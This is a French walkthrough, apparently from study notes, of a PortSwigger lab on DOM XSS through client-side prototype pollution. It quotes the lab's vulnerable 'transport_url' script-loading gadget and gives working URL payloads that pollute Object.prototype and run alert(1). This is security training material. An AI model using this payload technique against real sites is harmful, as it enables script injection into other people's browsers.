---
icon: code-branch
---

# XSS DOM via prototype pollution côté client

#### DOM XSS via client-side prototype pollution

{% embed url="https://portswigger.net/web-security/prototype-pollution/client-side/lab-prototype-pollution-dom-xss-via-client-side-prototype-pollution" %}

#### Contexte du lab

L’application est vulnérable à une **XSS DOM** déclenchée grâce à une **pollution du prototype** (client-side).\
Objectif : **polluer `Object.prototype`** avec une propriété utile, trouver un **gadget** dans le JS qui l’exploite, puis exécuter `alert()`.

### 1) Observation de la pollution du prototype

#### Source de pollution (dans l’URL)

On peut injecter des propriétés dans `__proto__` via les paramètres :

<pre class="language-javascript"><code class="lang-javascript"><strong>/?__proto__[foo]=bar
</strong></code></pre>

#### Vérification dans la console

Après la navigation, on vérifie que la propriété “fuit” dans tous les objets :

```javascript
console.log({}.foo) 
```

<figure><img src="../../.gitbook/assets/image (128).png" alt="" width="563"><figcaption></figcaption></figure>

### 2) Code vulnérable côté client

Le site contient une logique de “search logger” :

```javascript
async function logQuery(url, params) {
    try {
        await fetch(url, {method: "post", keepalive: true, body: JSON.stringify(params)});
    } catch(e) {
        console.error("Failed storing query");
    }
}

async function searchLogger() {
    let config = {params: deparam(new URL(location).searchParams.toString())};

    if(config.transport_url) {
        let script = document.createElement('script');
        script.src = config.transport_url;
        document.body.appendChild(script);
    }

    if(config.params && config.params.search) {
        await logQuery('/logger', config.params);
    }
}

window.addEventListener("load", searchLogger);
```

Point clé : le code lit **`config.transport_url`** et l’utilise comme **source d’un `<script>`**.

### 3) Gadget exploitable identifié

#### Gadget

* `config.transport_url`

#### Pourquoi c’est dangereux

Si `transport_url` existe (même via le prototype), le script fait :

* création d’un `<script>`
* `script.src = config.transport_url`
* insertion dans le DOM

Donc on peut forcer le navigateur à charger un script depuis une URL contrôlée.

### 4) Exploitation : déclencher la XSS

#### Payload (pollution + exécution)

On pollue `Object.prototype.transport_url` avec une URL `data:` qui exécute `alert(1)` :

```javascript
?__proto__[transport_url]=data:,alert(1)
```

<figure><img src="../../.gitbook/assets/image (115).png" alt=""><figcaption></figcaption></figure>

#### Effet côté DOM

Le code finit par générer quelque chose équivalent à :

```javascript
<script src="data:,alert(1)"></script>
```
